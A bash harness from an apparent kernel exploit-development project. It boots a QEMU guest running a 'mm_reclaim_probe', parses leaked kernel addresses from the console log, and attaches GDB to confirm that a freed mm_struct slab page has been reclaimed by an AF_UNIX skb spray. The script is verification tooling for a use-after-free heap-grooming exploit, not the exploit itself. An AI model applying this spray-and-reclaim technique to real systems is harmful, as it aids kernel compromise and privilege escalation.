#!/bin/bash
# Boot the reclaim probe with a gdbstub, wait for its post-reclaim hold window,
# then attach GDB and verify -- from outside the guest -- that the freed
# mm_struct slab page is now owned by an AF_UNIX skb carrying our payload.
#
# Why one script: the hold window is the only moment the target page is
# guaranteed to still be owned by the spray, so the boot and the attach must be
# coordinated rather than issued as two independent tool calls.
#
# Why the mm/page/marker come from the console log: the probe is a non-PIE
# static binary at 0x400000, and add-symbol-file relocates it a second time so
# user-space symbol reads miss.  Parsing the one line it prints is simpler and
# does not depend on getting that relocation right.
set -u
cd "$(dirname "$0")/../.." || exit 1

NAME="${1:-reclaim-verify}"
LOG="work/logs/$NAME.log"
OUT="work/logs/$NAME.out"
rm -f "$LOG" "$OUT"

QEMU_DEBUG=1 bash scripts/run-exploit.sh exploit/build/mm_reclaim_probe "$NAME" 1200 \
    0xffffffc000000000,0xffffffc080000000 >"$OUT" 2>&1 &
QEMU_PID=$!

echo "[verify] waiting for RECLAIM_HOLD in $LOG"
for i in $(seq 1 300); do
    if grep -aq "RECLAIM_HOLD" "$LOG" 2>/dev/null; then
        echo "[verify] hold reached after ~$((i * 3))s"
        break
    fi
    # If QEMU already exited there is no point waiting out the full timeout.
    if ! kill -0 $QEMU_PID 2>/dev/null; then
        echo "[verify] QEMU exited before the hold"
        break
    fi
    sleep 3
done

if ! grep -aq "RECLAIM_HOLD" "$LOG" 2>/dev/null; then
    echo "[verify] probe never reached the hold; last markers:"
    grep -aE "^\[(probe|groom|leak|reclaim|ks)\]|MM_LEAKED|gave up" "$LOG" | tail -15
    kill $QEMU_PID 2>/dev/null
    exit 1
fi

LINE=$(grep -a "RECLAIM_HOLD" "$LOG" | tail -1)
echo "[verify] $LINE"

MM=$(echo "$LINE"     | sed -n 's/.*mm=\(0x[0-9a-f]*\).*/\1/p')
PAGE=$(echo "$LINE"   | sed -n 's/.*page=\(0x[0-9a-f]*\).*/\1/p')
MARKER=$(echo "$LINE" | sed -n 's/.*marker=\(0x[0-9a-f]*\).*/\1/p')

if [ -z "$MM" ] || [ -z "$PAGE" ] || [ -z "$MARKER" ]; then
    echo "[verify] could not parse RECLAIM_HOLD: $LINE"
    kill $QEMU_PID 2>/dev/null
    exit 1
fi

# struct page * for that linear address.  The linear map is 1 GiB aligned and
# covers 2 GiB, so the low 31 bits give the page's offset from the base; the
# vmemmap window is fixed at 0xffffffbf00000000 and struct page is 64 bytes
# (STRUCT_PAGE_MAX_SHIFT=6, confirmed with pahole).
PAGE_STRUCT=$(python3 - "$PAGE" <<'PY'
import sys
va = int(sys.argv[1], 16)
off = va & 0x7fffffff
pfn = off >> 12
print(hex(0xffffffbf00000000 + pfn * 64))
PY
)

echo "[verify] mm=$MM page=$PAGE marker=$MARKER page_struct=$PAGE_STRUCT"

GDB="$PWD/toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-gdb"
[ -x "$GDB" ] || GDB=gdb

echo "[verify] attaching gdb"
timeout 300 "$GDB" -q -batch \
    -ex "set \$mm=$MM" \
    -ex "set \$page_va=$PAGE" \
    -ex "set \$marker=$MARKER" \
    -ex "set \$page_struct=$PAGE_STRUCT" \
    -x work/mm-reclaim/verify-reclaim.gdb 2>&1 | tail -60

wait $QEMU_PID 2>/dev/null
echo "[verify] done"